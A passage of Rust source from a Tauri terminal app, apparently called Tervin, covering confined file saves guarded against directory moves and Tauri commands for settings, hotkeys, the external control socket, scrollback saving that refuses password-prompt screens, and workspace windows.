                    return Err(std::io::Error::other("not a regular file"));
                }
                let mut now = Vec::new();
                file.take(expected.len() as u64 + 1).read_to_end(&mut now)?;
                Ok(now)
            });
            !now.is_ok_and(|now| now == expected)
        }
        _ => false,
    };

    // **The file being replaced is kept aside until the save is known to be inside (#246).**
    // A second name for it, made in the held directory, so a directory found outside on the
    // second sample below gets it back under its own name rather than losing it. A hard
    // link and not a copy: no byte of it is read or written, and a filesystem that refuses
    // one leaves the save as it was before, saying so if the directory then moves.
    let aside_name = crate::work::temp_path(Path::new(""), &name.to_string_lossy());
    let aside_c = c_string(aside_name.as_os_str())?;
    let create = matches!(expected, Expected::Absent);
    let kept = (replaces && !changed && !create && written.is_ok())
        .then(|| {
            // SAFETY: `dir` is open and both names are NUL-terminated strings that outlive
            // the call. No `AT_SYMLINK_FOLLOW`: the entry itself gets the second name.
            retrying(|| unsafe {
                libc::linkat(
                    dir.as_raw_fd(),
                    name_c.as_ptr(),
                    dir.as_raw_fd(),
                    aside_c.as_ptr(),
                    0,
                )
            })
        })
        .transpose();
    let unkeep = || {
        if matches!(kept, Ok(Some(_))) {
            // SAFETY: as for the link. A failure leaves a uuid-named second link to the
            // file, as a failed cleanup of the temporary file leaves that file.
            let _ = retrying(|| unsafe { libc::unlinkat(dir.as_raw_fd(), aside_c.as_ptr(), 0) });
        }
    };

    let exists = |target: &Path| {
        CommandError::new(
            "already_exists",
            format!(
                "{} is already on disk, and this save had nothing of it to compare, so it \
                 would have replaced a file it never read. Nothing was written.",
                target.display()
            ),
        )
    };
    let renamed = if create && replaces {
        Err(exists(target))
    } else if changed {
        Err(CommandError::new(
            "changed_on_disk",
            format!(
                "{} changed on disk after it was opened here, and before this save would have \
                 replaced it. Nothing was written.",
                target.display()
            ),
        ))
    } else {
        Ok(())
    };
    let renamed = renamed
        .and(written.map_err(|e| failed(e, &temp)))
        .and_then(|()| {
            // SAFETY: `dir` is open and both names are NUL-terminated strings that outlive
            // the call.
            retrying(|| unsafe {
                if create {
                    // The kernel's refusal, so a file made by another program after the
                    // look above is not replaced either.
                    #[cfg(target_os = "macos")]
                    return libc::renameatx_np(
                        dir.as_raw_fd(),
                        temp_c.as_ptr(),
                        dir.as_raw_fd(),
                        name_c.as_ptr(),
                        libc::RENAME_EXCL,
                    );
                    #[cfg(target_os = "linux")]
                    return libc::renameat2(
                        dir.as_raw_fd(),
                        temp_c.as_ptr(),
                        dir.as_raw_fd(),
                        name_c.as_ptr(),
                        libc::RENAME_NOREPLACE,
                    );
                }
                libc::renameat(
                    dir.as_raw_fd(),
                    temp_c.as_ptr(),
                    dir.as_raw_fd(),
                    name_c.as_ptr(),
                )
            })
            .map_err(|e| match e.kind() {
                std::io::ErrorKind::AlreadyExists if create => exists(target),
                _ => failed(e, target),
            })
        });
    if let Err(error) = renamed {
        // SAFETY: as for the rename. A failure here leaves a uuid-named file behind
        // and is not worth replacing the error that explains why.
        let _ = retrying(|| unsafe { libc::unlinkat(dir.as_raw_fd(), temp_c.as_ptr(), 0) });
        unkeep();
        return Err(error);
    }

    // The second half of the contract on `replace_beside`: the directory was inside
    // when it was asked, and it is asked again now that the file is in it.
    let now = held_directory_path(&dir);
    if now.as_ref().is_ok_and(|real| inside(real, &held)) {
        unkeep();
        return Ok(());
    }
    let went = match &now {
        Ok(real) => format!("was moved to {}", real.display()),
        Err(e) => format!("could not be found again ({e})"),
    };
    // The file that was there goes back under its name, over what the save wrote, which is
    // gone with that rename. Where it was not kept aside, the name is unlinked as before.
    if let Ok(Some(_)) = kept {
        // SAFETY: `dir` is open and both names are NUL-terminated strings that outlive
        // the call.
        let restored = retrying(|| unsafe {
            libc::renameat(
                dir.as_raw_fd(),
                aside_c.as_ptr(),
                dir.as_raw_fd(),
                name_c.as_ptr(),
            )
        });
        let left = match restored {
            Ok(_) => format!(
                "Tervin put back the {} that was in that directory before the save, in place \
                 of what the save wrote.",
                name.to_string_lossy()
            ),
            Err(e) => format!(
                "Tervin could not put back the {0} that was there before the save ({e}); it \
                 is still in that directory as {1}, and {0} holds what the save wrote.",
                name.to_string_lossy(),
                aside_name.display()
            ),
        };
        return Err(CommandError::new(
            "write_failed",
            format!(
                "{} {went} while this save was in flight, which is outside where Tervin \
                 writes. {left}",
                parent.display()
            ),
        ));
    }
    // SAFETY: `dir` is open and `name_c` is a NUL-terminated string that outlives the
    // call.
    let removed = retrying(|| unsafe { libc::unlinkat(dir.as_raw_fd(), name_c.as_ptr(), 0) });
    let left = match (&removed, replaces) {
        (Err(e), _) => format!(
            "Tervin could not unlink {} there, the name it had written to: {e}.",
            name.to_string_lossy()
        ),
        (Ok(_), true) => format!(
            "Tervin unlinked {0} there, the name it had written to. The {0} that was in \
             that directory before was replaced by the save and is gone with it, because it \
             could not be kept aside ({1}).",
            name.to_string_lossy(),
            kept.err()
                .map_or_else(|| "no second name was made".to_string(), |e| e.to_string())
        ),
        (Ok(_), false) => format!(
            "Tervin unlinked {} there, the name it had written to; no file had that name \
             before the save.",
            name.to_string_lossy()
        ),
    };
    Err(CommandError::new(
        "write_failed",
        format!(
            "{} {went} while this save was in flight, which is outside where Tervin \
             writes. {left}",
            parent.display()
        ),
    ))
}

/// Run a raw call again for as long as a signal is what stopped it.
///
/// None of `open`, `openat`, `fstatat`, `mkdirat`, `renameat` or `unlinkat` restarts
/// itself, and one of them is the cleanup after a refused save: interrupted and not
/// retried, it leaves behind the temporary file it was there to remove.
///
/// Up to [`MAX_INTERRUPTIONS`] times, and then the interruption is the answer.
#[cfg(any(target_os = "macos", target_os = "linux"))]
fn retrying(mut call: impl FnMut() -> libc::c_int) -> std::io::Result<libc::c_int> {
    let mut interrupted = 0;
    loop {
        let answer = call();
        if answer != -1 {
            return Ok(answer);
        }
        let error = std::io::Error::last_os_error();
        if error.kind() != std::io::ErrorKind::Interrupted || interrupted == MAX_INTERRUPTIONS {
            return Err(error);
        }
        interrupted += 1;
    }
}

/// How many signals in a row [`retrying`] sits through before refusing.
///
/// A signal interrupts the one call it lands on, so the next attempt ordinarily
/// succeeds. A hundred in a row is something delivering them without pause, and a save
/// waiting on that would hang the command with nothing on screen; the refusal carries
/// the interruption's own error instead.
#[cfg(any(target_os = "macos", target_os = "linux"))]
const MAX_INTERRUPTIONS: u32 = 100;

/// Open the directory `name`, below `parent` when there is one and by path when there
/// is not, refusing a last name that is a link.
#[cfg(any(target_os = "macos", target_os = "linux"))]
fn open_directory(
    parent: Option<&std::os::fd::OwnedFd>,
    name: &std::ffi::CStr,
) -> std::io::Result<std::os::fd::OwnedFd> {
    use std::os::fd::{AsRawFd, FromRawFd};

    let at = parent.map_or(libc::AT_FDCWD, |parent| parent.as_raw_fd());
    // SAFETY: `at` is an open descriptor or `AT_FDCWD`, and `name` is a NUL-terminated
    // string that outlives the call.
    let fd = retrying(|| unsafe {
        libc::openat(
            at,
            name.as_ptr(),
            libc::O_RDONLY | libc::O_DIRECTORY | libc::O_NOFOLLOW | libc::O_CLOEXEC,
        )
    })?;
    // SAFETY: `fd` was returned by the `openat` above and nothing else owns it.
    Ok(unsafe { std::os::fd::OwnedFd::from_raw_fd(fd) })
}

/// Where an open directory is, from the kernel rather than from the name it was opened
/// by.
#[cfg(target_os = "macos")]
fn held_directory_path(dir: &std::os::fd::OwnedFd) -> std::io::Result<PathBuf> {
    use std::os::fd::AsRawFd;
    use std::os::unix::ffi::OsStrExt;

    // `F_GETPATH` is documented to need a buffer of `MAXPATHLEN`, which is `PATH_MAX`.
    let mut buffer = [0u8; libc::PATH_MAX as usize];
    // SAFETY: `dir` is open, and `F_GETPATH` writes at most `PATH_MAX` bytes including
    // the terminator into the buffer it is handed, which is that long.
    if unsafe { libc::fcntl(dir.as_raw_fd(), libc::F_GETPATH, buffer.as_mut_ptr()) } == -1 {
        return Err(std::io::Error::last_os_error());
    }
    let end = buffer.iter().position(|b| *b == 0).unwrap_or(buffer.len());
    Ok(PathBuf::from(std::ffi::OsStr::from_bytes(&buffer[..end])))
}

#[cfg(target_os = "linux")]
fn held_directory_path(dir: &std::os::fd::OwnedFd) -> std::io::Result<PathBuf> {
    use std::os::fd::AsRawFd;
    std::fs::read_link(format!("/proc/self/fd/{}", dir.as_raw_fd()))
}

/// A platform with no way to ask where an open directory is gets a refusal and not the
/// same write by path: a weaker save that reports success is a boundary claimed and
/// not held.
#[cfg(not(any(target_os = "macos", target_os = "linux")))]
fn write_beside_after(
    target: &Path,
    _text: &str,
    _permissions: Option<std::fs::Permissions>,
    _expected: Expected<'_>,
    _inside: &dyn Fn(&Path, &std::fs::Metadata) -> bool,
    _interference: impl FnOnce(&Path),
) -> Result<()> {
    Err(confined_writes_unbuilt(target))
}

#[cfg(not(any(target_os = "macos", target_os = "linux")))]
fn confined_writes_unbuilt(target: &Path) -> CommandError {
    CommandError::new(
        "write_failed",
        format!(
            "{} was not saved: Tervin's confined writes are built for macOS and Linux \
             only, and it does not write a file into a directory it cannot hold. Nothing \
             was written.",
            target.display()
        ),
    )
}

/// What the index currently holds, for the settings pane.
#[derive(Debug, Serialize)]
pub struct IndexStatus {
    pub root: String,
    pub files: usize,
    pub directories: usize,
    pub truncated: bool,
    pub duration_ms: u64,
}

#[tauri::command]
pub fn path_index_status(state: State<'_, Arc<AppState>>) -> IndexStatus {
    let snapshot = state.files.snapshot();
    IndexStatus {
        root: snapshot.root.display().to_string(),
        files: snapshot.file_count(),
        directories: snapshot.dir_count(),
        truncated: snapshot.truncated,
        duration_ms: snapshot.duration_ms,
    }
}

/// Re-walk the project.
///
/// Explicit rather than watched: a filesystem watcher on a large tree costs more
/// than it saves, and completion staleness is measured in seconds of annoyance
/// rather than correctness.
#[tauri::command]
pub async fn path_index_rebuild(state: State<'_, Arc<AppState>>) -> Result<IndexStatus> {
    let app = state.inner().clone();
    let root = state.project_root();
    blocking(move || {
        // Through the task producer rather than straight to `FileIndex`, so a rebuild
        // started from Settings appears in the rail exactly as the startup walk does.
        let snapshot = crate::tasks::index_project(&app.tasks, &app.files, &root);
        Ok(IndexStatus {
            root: snapshot.root.display().to_string(),
            files: snapshot.file_count(),
            directories: snapshot.dir_count(),
            truncated: snapshot.truncated,
            duration_ms: snapshot.duration_ms,
        })
    })
    .await
}

// ============================================================ tasks

/// Background work this session, newest first.
///
/// The whole registry rather than a page of it: it is bounded at sixty-four entries
/// and a limit argument would be a bound on top of a bound, with the outer one free
/// to disagree with what `task://changed` has already delivered.
///
/// Read on mount as well as listened to, because both producers run inside
/// `AppState::new` — before Tauri has a handle to announce through. A UI that only
/// listened would miss the startup prune every single launch.
#[tauri::command]
pub fn tasks_list(state: State<'_, Arc<AppState>>) -> Vec<tervin_core::task::Task> {
    state.tasks.list()
}

// ============================================================ system load

/// What this machine is doing, and how much of it Tervin started.
///
/// The measurement is [`crate::system_load`]; what this adds is the one thing that
/// module cannot know for itself. Panes held by a daemon are not children of this
/// window, so under a supervisor the attribution is a floor and the module is told why
/// rather than left to report a total it cannot support.
///
/// Off the async runtime, because the reading is two subprocesses and the module header
/// above says nothing blocking runs there. Measured at 27ms a reading on a ten-core
/// machine, which is also why the caller polls slowly.
#[tauri::command]
pub async fn system_load(
    state: State<'_, Arc<AppState>>,
) -> Result<crate::system_load::SystemLoad> {
    let unattributable = match state.terminals.status().kind {
        crate::state::SupervisorKind::Daemon => {
            Some(crate::system_load::PANES_UNDER_A_SUPERVISOR.to_string())
        }
        crate::state::SupervisorKind::Window => None,
    };
    // This process, because every pane this window opens and every agent an adapter
    // launches is spawned from here: its descendants are exactly what Tervin started.
    let tervin = std::process::id();
    blocking(move || Ok(crate::system_load::read(tervin, unattributable))).await
}

// ============================================================ the toolchain

/// Which `node` and which `pnpm` this machine has, for the two version fields the strip
/// draws.
///
/// **It takes no parameters, and that is the point of it.** The programs it will run are
/// two literals in [`crate::toolchain`], so the webview has no way to ask the host to
/// start something of its choosing and read back what it printed. A command that took a
/// binary name would be a general-purpose "run this and tell me what it said", which is a
/// different thing entirely from two fields in a status bar.
///
/// Off the async runtime, because resolution can consult the user's login shell and the
/// answer costs up to two subprocesses. Both are paid once per process: the module keeps
/// every answer that will not change, and deliberately keeps none that might.
#[tauri::command]
pub async fn toolchain() -> Result<crate::toolchain::Toolchain> {
    blocking(move || Ok(crate::toolchain::read())).await
}

// ======================================================== frontend logging

/// Record a message from the UI in Tervin's own log.
///
/// Without this, a frontend failure is invisible: the webview has no console a
/// user can reach, and a crashed React tree renders a blank window with nothing
/// to report. Routing UI errors through here means `TERVIN_LOG=debug tervin`
/// shows what actually went wrong.
#[tauri::command]
pub fn ui_log(level: String, message: String, detail: Option<String>) {
    let detail = detail.unwrap_or_default();
    match level.as_str() {
        "error" => tracing::error!(target: "tervin::ui", "{message}{}{detail}",
            if detail.is_empty() { "" } else { "\n" }),
        "warn" => tracing::warn!(target: "tervin::ui", "{message}"),
        "debug" => tracing::debug!(target: "tervin::ui", "{message}"),
        _ => tracing::info!(target: "tervin::ui", "{message}"),
    }
}

// ============================================================ settings

#[tauri::command]
pub async fn settings_get(state: State<'_, Arc<AppState>>, key: String) -> Result<Option<String>> {
    let store = state.store.clone();
    blocking(move || store.kv_get(&key).map_err(CommandError::from)).await
}

#[tauri::command]
pub async fn settings_set(
    state: State<'_, Arc<AppState>>,
    key: String,
    value: String,
) -> Result<()> {
    let store = state.store.clone();
    blocking(move || {
        if !crate::settings_file::mirrors(&key) {
            return write_setting(&store, &key, &value);
        }
        // Into `settings.toml` as well (#333), under the lock its reload takes, so the row
        // and the file change in one order. An unreadable old row only means every field
        // is written back.
        let _guard = crate::settings_file::lock();
        let before = store.kv_get(&key).ok().flatten();
        write_setting(&store, &key, &value)?;
        let path = crate::settings_file::path();
        crate::settings_file::write_back(&store, &path, &key, before.as_deref(), &value);
        Ok(())
    })
    .await
}

/// Keys [`settings_set`] refuses, each with the writer that owns it (#261).
///
/// Every one is a record its owner makes with work or a check of its own: consent only
/// after comparing digests, `ctl.enabled` with the socket started or stopped, a chord
/// only once the system took it. A write from here would skip that and leave a stored
/// value the rest of Tervin reads as the result of a check that never ran. Spelled with
/// the owners' own constants, so a renamed key moves its refusal with it. What this does
/// not guard: a key a writer added later is refused only once somebody adds its row.
/// A key only the window reads and acts on (the clipboard grants, the Touch ID switch)
/// is not here: anything that can call this is the window already.
const OWNED_KEYS: &[(&str, &str)] = &[
    (crate::state::CTL_KEY, "ctl_set"),
    (crate::state::TRIGGERS_KEY, "triggers_save"),
    (crate::state::RETENTION_KEY, "history_set_retention"),
    (crate::hotkey::HOTKEY_KEY, "hotkey_set"),
    (crate::hotkey::QUICK_HOTKEY_KEY, "quick_terminal_set_chord"),
    (
        crate::state::NOTIFICATIONS_KEY,
        "notification_settings_save",
    ),
    (
        crate::macos::keep_awake::SETTING,
        "the Keep Mac Awake menu item",
    ),
    (
        crate::connection_profiles::STORE_KEY,
        "connection_profile_save",
    ),
    (crate::state::LAST_PROJECT_KEY, "opening a project"),
    (crate::mcp_server::SEEN_KEY, "tervin mcp"),
];

/// The prefixes a command of its own writes, each with that command.
const OWNED_PREFIXES: &[(&str, &str)] = &[
    (
        crate::state::WORKSPACE_CONSENT_PREFIX,
        "workspace_dir_consent",
    ),
    (
        crate::state::WORKSPACE_CONSENT_BYTES_PREFIX,
        "workspace_dir_consent",
    ),
    (crate::state::USER_RULE_PREFIX, "rules_add"),
    (crate::state::RULE_SWITCH_PREFIX, "rules_switch"),
    (
        crate::project_rules::APPROVAL_PREFIX,
        "rules_project_answer",
    ),
    (crate::knowledge::INDEX_PREFIX, "knowledge_settings_save"),
    (crate::knowledge::EMBEDDER_PREFIX, "knowledge_settings_save"),
    (
        crate::knowledge::TRANSCRIPTS_PREFIX,
        "knowledge_settings_save",
    ),
    (crate::knowledge::ANSWERED_PREFIX, "knowledge_search"),
];

/// What [`settings_set`] does with a key and a value: refuses a key another writer owns,
/// before anything is written, and stores any other.
pub fn write_setting(store: &block_engine::Store, key: &str, value: &str) -> Result<()> {
    let owner = OWNED_KEYS
        .iter()
        .find(|(owned, _)| *owned == key)
        .or_else(|| {
            OWNED_PREFIXES
                .iter()
                .find(|(prefix, _)| key.starts_with(prefix))
        });
    if let Some((_, owner)) = owner {
        return Err(CommandError::new(
            "reserved_setting",
            format!("{key} is written by {owner}, not by settings_set. Nothing was changed."),
        ));
    }
    store.kv_set(key, value).map_err(CommandError::from)
}

/// External control as it stands: whether the switch is on, and whether a socket is
/// bound behind it.
///
/// Both, because since slice 34.1d they are two facts rather than one. The stored row
/// gates the Apple event verbs as well as the socket, so it is the switch and it is what
/// the tick is drawn from; whether a listener is running is an observation about one of
/// the two routes, and a bind that failed is exactly where the two part company. That is
/// the same distinction [`hotkey_status`] draws between a chosen chord and a registered
/// one — with the difference that here the chosen half is itself a gate.
#[tauri::command]
pub fn ctl_status(state: State<'_, Arc<AppState>>) -> crate::ctl::CtlStatus {
    crate::ctl::status(&state)
}

/// Turn the external control socket on or off, live.
///
/// On is a real listener before the setting says so, off is no socket file before the
/// setting says so — `ctl::apply` owns that ordering. Everything the socket can then
/// do is decided in `crate::ctl`, and the wiring here is deliberately the same
/// `CtlDeps::for_state` the startup path uses, so a socket enabled from Settings and
/// one restored at launch cannot behave differently.
#[tauri::command]
pub async fn ctl_set(
    app: AppHandle,
    state: State<'_, Arc<AppState>>,
    enabled: bool,
) -> Result<crate::ctl::CtlStatus> {
    let state = Arc::clone(&state);
    blocking(move || {
        let deps = crate::ctl::CtlDeps::for_state(
            &state,
            crate::ctl::open_tab_emitter(app.clone()),
            crate::ctl::approval_resolved_emitter(app.clone()),
        )
        .windowed(crate::ctl::window_emitter(app.clone(), Arc::clone(&state)))
        .launching(crate::ctl::task_launcher(app.clone(), Arc::clone(&state)))
        .telling(crate::ctl::requests_emitter(app, state.store.clone()));
        crate::ctl::apply(&state, deps, enabled).map_err(|e| CommandError::new("ctl", e))
    })
    .await
}

/// The person attaching a pane's screen from its menu, for one `tervin ctl read-screen`
/// (spec 040 T028). The screen is what the window draws for that pane; the host keeps it for
/// one read within five minutes.
#[tauri::command]
pub fn ctl_attach_screen(
    state: State<'_, Arc<AppState>>,
    pane_id: String,
    screen: crate::ctl::screen::Screen,
) -> Result<()> {
    attach_screen(&state, &pane_id, screen)
}

/// [`ctl_attach_screen`]'s checks and its keeping, without a window, for the tests.
pub fn attach_screen(
    state: &Arc<AppState>,
    pane_id: &str,
    screen: crate::ctl::screen::Screen,
) -> Result<()> {
    // Nothing could read it, and kept it would be served the moment the switch went on.
    if !crate::ctl::is_enabled(&state.store) {
        return Err(CommandError::new(
            "ctl",
            "External control is off, so there is nothing an agent could read the screen \
             through. Turn it on under Settings, in Bridge, then attach the pane again.",
        ));
    }
    if state.is_secure_input(&PaneId::from_external(pane_id)) {
        return Err(CommandError::new(
            "ctl",
            "This pane is reading input it does not echo (a password prompt), so its screen \
             was not attached. Attach it again once the prompt is answered.",
        ));
    }
    if let Some(why) = crate::ctl::screen::unfit(&screen) {
        return Err(CommandError::new("ctl", why));
    }
    if !state.ctl_pane_rows().iter().any(|p| p.id == pane_id) {
        return Err(CommandError::new(
            "ctl",
            format!("No pane {pane_id} in this window, so nothing was attached."),
        ));
    }
    state.screens.attach(pane_id, screen);
    Ok(())
}

/// The global hotkey as it stands: the chord chosen, and whether the OS took it.
///
/// Read from application state rather than from the settings table, and the difference
/// is the point. The table holds what the user chose; this holds what is registered
/// right now, and a chord the system refused is exactly where the two part company.
#[tauri::command]
pub fn hotkey_status(state: State<'_, Arc<AppState>>) -> crate::hotkey::HotkeyStatus {
    state.hotkey.status()
}

/// Set — or, with `None`, remove — the chord that summons the window.
///
/// Stored only after the registration was accepted, so the setting cannot outlive the
/// capability it describes: a chord another application already holds comes back as an
/// error naming what the system said, and nothing is written. The previous hotkey is
/// still in force in that case, which is why [`crate::hotkey::apply`] registers before
/// it releases.
///
/// Registration itself never crosses to the webview. The plugin's own `register`
/// command would need `global-shortcut:allow-register` in `capabilities/default.json`,
/// which is the power to take any chord on the machine and decide what it does; this
/// takes an accelerator and can only ever attach it to `summon_or_hide`.
#[tauri::command]
pub async fn hotkey_set(
    app: AppHandle,
    state: State<'_, Arc<AppState>>,
    accelerator: Option<String>,
) -> Result<crate::hotkey::HotkeyStatus> {
    set_chord(app, &state, crate::hotkey::Slot::Summon, accelerator).await
}

/// The quick terminal's chord as it stands. [`hotkey_status`] for the other slot.
#[tauri::command]
pub fn quick_terminal_status(state: State<'_, Arc<AppState>>) -> crate::hotkey::HotkeyStatus {
    state.quick_hotkey.status()
}

/// Set, or with `None` remove, the chord that drops the quick terminal down.
///
/// [`hotkey_set`] for the other slot, with one refusal more: the summon chord's own. Nothing
/// is built while this is unset; the window is made by the first press (`crate::quick`).
#[tauri::command]
pub async fn quick_terminal_set_chord(
    app: AppHandle,
    state: State<'_, Arc<AppState>>,
    accelerator: Option<String>,
) -> Result<crate::hotkey::HotkeyStatus> {
    set_chord(app, &state, crate::hotkey::Slot::Quick, accelerator).await
}

async fn set_chord(
    app: AppHandle,
    state: &Arc<AppState>,
    slot: crate::hotkey::Slot,
    accelerator: Option<String>,
) -> Result<crate::hotkey::HotkeyStatus> {
    let state = Arc::clone(state);
    blocking(move || {
        let status = crate::hotkey::apply(&app, &state, slot, accelerator.as_deref())
            .map_err(|e| CommandError::new("hotkey", e))?;
        // An empty value rather than a deleted row: `kv_set` is the only write the
        // store offers, and `hotkey::chosen` reads an empty string and an absent key
        // as the same state — no hotkey.
        //
        // The error names what did and did not happen, because the two have parted
        // company by this point: the operating system has the chord for the rest of
        // this run, and the next launch will not ask for it. "Could not be saved" alone
        // would leave the user pressing a hotkey that works today and not tomorrow with
        // nothing said about why.
        state
            .store
            .kv_set(slot.key(), accelerator.as_deref().unwrap_or_default())
            .map_err(|e| {
                CommandError::new(
                    "hotkey",
                    format!(
                        "the hotkey is registered for this session but the setting could \
                         not be saved, so it will not come back on the next launch: {e}"
                    ),
                )
            })?;
        Ok(status)
    })
    .await
}

/// Save a pane's terminal output so it can be restored.
///
/// Keyed by the pane id that the *saved session* records, because pane ids are generated
/// per run — restoring maps the old key onto whichever pane takes its place.
///
/// `pane_id` is a second, different id: the backend's, naming the live pty this body was
/// serialised from. It is what makes the refusal below possible, and it is optional
/// because a pane whose session never started has no backend id to give — such a pane
/// has also never run anything, so there is nothing to refuse.
#[tauri::command]
pub async fn scrollback_save(
    state: State<'_, Arc<AppState>>,
    window: tauri::Window,
    pane_key: String,
    pane_id: Option<String>,
    program: Option<String>,
    cwd: Option<String>,
    body: String,
) -> Result<()> {
    // Kept from before the row exists (#330): another window's prune between this write and
    // this window's next `scrollback_retain` would otherwise delete it.
    state
        .retained_scrollback
        .lock()
        .entry(window.label().to_string())
        .or_default()
        .push(pane_key.clone());
    let state = Arc::clone(&state);
    blocking(move || save_scrollback(&state, &pane_key, pane_id.as_deref(), program, cwd, &body))
        .await
}

/// The body of [`scrollback_save`], reachable without a webview.
///
/// Separated for the reason [`resolve_request`] is: the gate below is a security
/// decision, and a decision only a `#[tauri::command]` can reach is a decision no test
/// can drive. `tests/secure_input_capture.rs` calls this one with a real `AppState`, a
/// real database and a real pane at a real password prompt.
///
/// **The refusal is the slice.** A serialised pane buffer is the pane's screen, and the
/// screen of a pane that is reading a password is the one screen Tervin must not put in
/// SQLite. The window declines to serialise it as well — see `store.ts`'s `saveSession`
/// — and this is the second lock on the same door, here because it is the last point
/// before the write and the only one that knows the pane's real state.
///
/// What is *lost* when this refuses, stated because it is a real cost: that pane keeps
/// whatever row the previous save left, so restoring it brings back an older screen than
/// the one on the display. The pane says it is holding a password prompt while it holds
/// one, which is where a user can see the reason.
pub fn save_scrollback(
    state: &Arc<AppState>,
    pane_key: &str,
    pane_id: Option<&str>,
    program: Option<String>,
    cwd: Option<String>,
    body: &str,
) -> Result<()> {
    if let Some(pane_id) = pane_id {
        if state.is_secure_input(&PaneId::from(pane_id.to_string())) {
            return Err(CommandError::new(
                "scrollback_save",
                "this pane is reading input it does not echo (a password prompt), so its \
                 screen was not saved. The previously saved screen is untouched, and \
                 saving resumes when the prompt is answered.",
            ));
        }
    }
    state
        .store
        .save_scrollback(pane_key, program.as_deref(), cwd.as_deref(), body)
        .map_err(CommandError::from)
}

/// Load a pane's saved output.
///
/// Returns nothing when the pane is now running a different program, so a shell's history
/// cannot be restored into an SSH session, and nothing for output past the history retention
/// window, which the startup prune may have failed to delete.
#[tauri::command]
pub async fn scrollback_load(
    state: State<'_, Arc<AppState>>,
    pane_key: String,
    program: Option<String>,
) -> Result<Option<String>> {
    let state = Arc::clone(&state);
    blocking(move || {
        let days = state.read_retention_days().map_err(CommandError::from)?;
        state
            .store
            .load_scrollback_within(&pane_key, program.as_deref(), days)
            .map_err(CommandError::from)
    })
    .await
}

/// Forget saved output for panes the session no longer contains.
///
/// Called after a session is saved, so closing a pane stops its output being kept. An
/// empty list clears everything, which is what turning session restore off must do.
///
/// Per window (#330): what is kept is the union of every workspace window's last list, so
/// one window's save does not delete the output another is about to restore.
#[tauri::command]
pub async fn scrollback_retain(
    state: State<'_, Arc<AppState>>,
    window: tauri::Window,
    pane_keys: Vec<String>,
) -> Result<usize> {
    let state = Arc::clone(&state);
    let label = window.label().to_string();
    blocking(move || {
        // The delete runs under the lock, so an older union cannot land after a newer one.
        let mut retained = state.retained_scrollback.lock();
        retained.insert(label, pane_keys);
        if !crate::window::restore_enabled(&state.store) {
            retained.clear();
        }
        let keep = retained_union(&retained);
        state
            .store
            .retain_scrollback(&keep)
            .map_err(CommandError::from)
    })
    .await
}

/// Every key any window asked to keep. Empty only when every window asked for none.
pub(crate) fn retained_union(
    retained: &std::collections::HashMap<String, Vec<String>>,
) -> Vec<String> {
    let mut keep: Vec<String> = retained.values().flatten().cloned().collect();
    keep.sort();
    keep.dedup();
    keep
}

#[tauri::command]
pub async fn workspace_save(
    state: State<'_, Arc<AppState>>,
    window: tauri::Window,
    id: String,
    name: String,
    json: String,
) -> Result<()> {
    // A window the person closed sends its session once more as it goes (`pagehide`), and
    // writing it would bring the window back at the next launch (#330). Dropped, not
    // refused: there is no one left to tell.
    let state = Arc::clone(&state);
    let label = window.label().to_string();
    blocking(move || {
        // Checked and written under the lock `window::closed` deletes under, so a save that
        // passed the check cannot land after the delete.
        let closed = state.closed_windows.lock();
        let session = id == crate::window::SESSION_ID || crate::window::saved_window(&id).is_some();
        if (id == crate::window::session_id(&label) && closed.contains(&label))
            // Switched off in another window, whose setting this page has not read (#330).
            || (session && !json.is_empty() && !crate::window::restore_enabled(&state.store))
        {
            return Ok(());
        }
        state
            .store
            .save_workspace(&id, &name, &json)
            .map_err(CommandError::from)
    })
    .await
}

#[tauri::command]
pub async fn workspace_load(state: State<'_, Arc<AppState>>, id: String) -> Result<Option<String>> {
    let store = state.store.clone();
    blocking(move || store.load_workspace(&id).map_err(CommandError::from)).await
}

/// Every saved workspace row as `(id, name)`, most recently written first.
///
/// The JSON is deliberately not included. A launch configuration carries a whole pane
/// tree and every pane's environment, and the caller wants the *names* — to draw a list
/// — far more often than it wants the documents. Whoever needs one asks for it by id.
#[tauri::command]
pub async fn workspace_list(state: State<'_, Arc<AppState>>) -> Result<Vec<(String, String)>> {
    let store = state.store.clone();
    blocking(move || store.list_workspaces().map_err(CommandError::from)).await
}

/// Open another workspace window, with its own tabs and panes (#330).
///
/// Only a workspace window may ask: the quick terminal has no ⌘N. `async` because a window
/// built from a synchronous command waits on the thread that has to build it.
#[tauri::command]
pub async fn window_new(app: AppHandle, window: tauri::Window) -> Result<()> {
    if !crate::window::is_workspace(window.label()) {
        return Err(CommandError::new(
            "not_a_workspace_window",
            "A new window is opened from a Tervin workspace window.",
        ));
    }
    let open = app.webview_windows();
    // A closed window's label is not reused in this run (#330): its close is still being
    // carried out, and must not act on the window that took its name.
    let closed = app.state::<Arc<AppState>>().closed_windows.lock().clone();
    let label = crate::window::next_label(
        open.keys()
            .map(String::as_str)
            .chain(closed.iter().map(String::as_str)),
    );
    crate::window::build_workspace(&app, &label)
        .map_err(|e| CommandError::new("window_new", e.to_string()))
}

#[tauri::command]
pub async fn workspace_delete(state: State<'_, Arc<AppState>>, id: String) -> Result<()> {
    let store = state.store.clone();
    blocking(move || store.delete_workspace(&id).map_err(CommandError::from)).await
}

#[tauri::command]
pub fn set_project_root(
    state: State<'_, Arc<AppState>>,
    app: AppHandle,
    window: tauri::Window,
    path: String,
) -> Result<String> {
    let path = PathBuf::from(shellexpand_tilde(&path));
    if !path.is_dir() {
        return Err(CommandError::new(
            "not_a_dir",
            "That path is not a directory.",
        ));
    }
    let before = state.project_root();
    let opened = open_project(&state, &path);
    root_moved(&app, &window, &before, &opened);
    Ok(opened)
}

/// The project root is the process's, so a window that moved it tells the others, which
/// adopt it as they adopt a `tervin://` project link (#330). Otherwise a window would act,
/// in Review or the Board, on a root another window chose while showing its own.
fn root_moved(app: &AppHandle, window: &tauri::Window, before: &Path, now: &str) {
    if before == Path::new(now) {
        return;
    }
    for label in app.webview_windows().into_keys() {
        if crate::window::is_workspace(&label) && label != window.label() {
            let _ = app.emit_to(
                label,
                LINK_OPENED_EVENT,
                serde_json::json!({ "kind": "project", "path": now }),
            );
        }
    }
}

/// Move the project root to the project enclosing a pane's working directory.
///
/// The owner's decision, taken on 2026-08-22: the project root follows the focused
/// pane's cwd. Which project a cwd is in, and when the window must refuse to move at
/// all, is [`crate::state::project_root_for`] and is written down there — the two
/// halves that live here are the directories that count as Tervin's own worktrees and
/// the fact that a root which has not changed is not a move.
///
/// Nothing about following is separately implemented: a change goes through
/// [`open_project`], the same body [`set_project_root`] and a `tervin://` link use, so
/// following a pane and choosing a project cannot drift into meaning different things
/// about the index, the remembered project or `.tervin/triggers.toml`.
///
